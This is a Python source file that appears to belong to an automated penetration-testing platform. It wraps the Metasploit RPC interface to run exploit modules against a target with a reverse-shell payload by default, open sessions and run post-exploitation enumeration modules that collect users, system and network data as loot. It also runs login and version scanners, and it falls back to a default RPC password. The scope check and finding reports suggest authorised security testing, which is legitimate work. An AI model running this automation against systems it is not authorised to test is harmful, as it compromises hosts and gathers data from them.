import subprocess
import json
import yaml
from typing import Dict, List, Any, Optional
import tempfile
import os
from pathlib import Path
from app.sdk.base import ToolWrapper, FindingParser

class MetasploitWrapper(ToolWrapper):
    """Metasploit Framework integration with automated exploitation"""
    
    def __init__(self):
        super().__init__("metasploit", {
            "path": "/usr/share/metasploit-framework",
            "rpc_host": "127.0.0.1",
            "rpc_port": 55553,
            "rpc_user": "msf",
            "rpc_pass": os.getenv("MSF_RPC_PASSWORD", "changeme"),
            "workspace": "overwatch"
        })
        self.msfrpc = None
    
    async def connect_rpc(self):
        """Connect to MSF RPC service"""
        try:
            from pymetasploit3.msfrpc import MsfRpcClient
            
            self.msfrpc = MsfRpcClient(
                self.config["rpc_pass"],
                server=self.config["rpc_host"],
                port=self.config["rpc_port"],
                ssl=False
            )
            return True
        except Exception as e:
            self.logger.error(f"MSF RPC connection failed: {e}")
            return False
    
    async def exploit(self, target: str, exploit_module: str, 
                     payload: str = "generic/shell_reverse_tcp",
                     options: Dict[str, str] = None) -> Dict[str, Any]:
        """
        Execute Metasploit exploit
        
        Args:
            target: Target IP/hostname
            exploit_module: MSF exploit module path
            payload: Payload to use
            options: Additional module options
        
        Returns:
            Exploitation results
        """
        if not self.check_scope(target):
            return {"error": "Target out of scope", "status": "blocked"}
        
        if not await self.connect_rpc():
            return {"error": "MSF RPC connection failed", "status": "failed"}
        
        try:
            # Create console
            console = self.msfrpc.consoles.console()
            
            # Set workspace
            console.write(f"workspace -a {self.config['workspace']}\n")
            console.read()
            
            # Use exploit module
            console.write(f"use {exploit_module}\n")
            console.read()
            
            # Set target
            console.write(f"set RHOSTS {target}\n")
            console.read()
            
            # Set payload
            console.write(f"set PAYLOAD {payload}\n")
            console.read()
            
            # Set additional options
            if options:
                for key, value in options.items():
                    console.write(f"set {key} {value}\n")
                    console.read()
            
            # Run exploit
            console.write("exploit -j\n")  # Run as job
            result = console.read()
            
            # Check for session
            console.write("sessions -l\n")
            sessions_output = console.read()
            
            # Parse results
            findings = []
            if "Meterpreter session" in sessions_output or "Command shell session" in sessions_output:
                # Successful exploitation
                session_id = self._extract_session_id(sessions_output)
                
                if session_id:
                    # Interact with session
                    console.write(f"sessions -i {session_id}\n")
                    session_info = console.read()
                    
                    # Gather system info
                    console.write("sysinfo\n")
                    sysinfo = console.read()
                    
                    # Run post modules
                    loot_data = await self._run_post_modules(console, session_id)
                    
                    findings.append({
                        "id": f"msf-exploit-{target}-{exploit_module.replace('/', '-')}",
                        "timestamp": self._get_timestamp(),
                        "tool": "metasploit",
                        "severity": "critical",
                        "category": "exploitation",
                        "title": f"Successful Exploit: {exploit_module}",
                        "description": f"Gained access to {target} using {exploit_module}",
                        "target": target,
                        "port": options.get("RPORT") if options else None,
                        "protocol": "tcp",
                        "evidence": {
                            "session_id": session_id,
                            "sysinfo": sysinfo,
                            "loot": loot_data,
                            "exploit_module": exploit_module,
                            "payload": payload
                        },
                        "cve": self._extract_cves(exploit_module),
                        "cvss": 9.0,  # Default high score for successful exploit
                        "remediation": "Apply security patches immediately. Isolate compromised system.",
                        "references": [
                            f"https://www.rapid7.com/db/modules/{exploit_module}",
                            "https://attack.mitre.org/techniques/T1190/"
                        ],
                        "raw_data": {
                            "console_output": result,
                            "sessions": sessions_output
                        }
                    })
            
            return {
                "status": "completed",
                "target": target,
                "exploit": exploit_module,
                "session_established": len(findings) > 0,
                "findings": findings,
                "console_output": result[:2000]
            }
            
        except Exception as e:
            self.logger.error(f"Metasploit exploit failed: {e}")
            return {"error": str(e), "status": "failed"}
    
    def _extract_session_id(self, sessions_output: str) -> Optional[str]:
        """Extract session ID from MSF output"""
        import re
        
        pattern = r"(\d+)\s+.*?(Meterpreter|Command shell)"
        match = re.search(pattern, sessions_output)
        return match.group(1) if match else None
    
    async def _run_post_modules(self, console, session_id: str) -> Dict[str, Any]:
        """Run post-exploitation modules"""
        loot = {}
        
        post_modules = [
            ("post/multi/gather/enum_users", {}),
            ("post/linux/gather/enum_system", {}),
            ("post/windows/gather/enum_logged_on_users", {}),
            ("post/multi/gather/enum_network", {}),
        ]
        
        for module, options in post_modules:
            try:
                console.write(f"use {module}\n")
                console.read()
                
                console.write(f"set SESSION {session_id}\n")
                console.read()
                
                # Set additional options
                for key, value in options.items():
                    console.write(f"set {key} {value}\n")
                    console.read()
                
                console.write("run\n")
                module_output = console.read()
                
                loot[module] = module_output[:1000]  # Store first 1000 chars
                
            except Exception as e:
                self.logger.error(f"Post module {module} failed: {e}")
        
        return loot
    
    def _extract_cves(self, exploit_module: str) -> List[str]:
        """Extract CVEs from exploit module name"""
        cve_patterns = [
            r"CVE-\d{4}-\d{4,7}",
            r"MS\d{2}-\d{3}",
        ]
        
        import re
        cves = []
        for pattern in cve_patterns:
            cves.extend(re.findall(pattern, exploit_module))
        
        return cves
    
    async def vulnerability_check(self, target: str, port: int, 
                                 service: str) -> Dict[str, Any]:
        """Check for known vulnerabilities using MSF auxiliary modules"""
        
        # Map services to vulnerability checks
        vuln_checks = {
            "ssh": [
                "auxiliary/scanner/ssh/ssh_version",
                "auxiliary/scanner/ssh/ssh_login"
            ],
            "ftp": [
                "auxiliary/scanner/ftp/ftp_version",
                "auxiliary/scanner/ftp/anonymous"
            ],
            "smb": [
                "auxiliary/scanner/smb/smb_version",
                "auxiliary/scanner/smb/smb_enumshares",
                "auxiliary/scanner/smb/smb_login"
            ],
            "http": [
                "auxiliary/scanner/http/http_version",
                "auxiliary/scanner/http/http_header",
                "auxiliary/scanner/http/robots_txt"
            ],
            "rdp": [
                "auxiliary/scanner/rdp/rdp_scanner"
            ]
        }
        
        checks = vuln_checks.get(service.lower(), [])
        results = []
        
        for check in checks:
            try:
                if not await self.connect_rpc():
                    continue
                
                console = self.msfrpc.consoles.console()
                console.write(f"use {check}\n")
                console.read()
                
                console.write(f"set RHOSTS {target}\n")
                console.read()
                
                if port:
                    console.write(f"set RPORT {port}\n")
                    console.read()
                
                console.write("run\n")
                output = console.read()
                
                if "VULNERABLE" in output or "Success" in output:
                    results.append({
                        "module": check,
                        "vulnerable": True,
                        "output": output[:500]
                    })
                
                console.write("exit\n")
                
            except Exception as e:
                self.logger.error(f"Vuln check {check} failed: {e}")
        
        return {
            "target": target,
            "port": port,
            "service": service,
            "checks_performed": len(checks),
            "vulnerabilities_found": len([r for r in results if r["vulnerable"]]),
            "results": results
        }
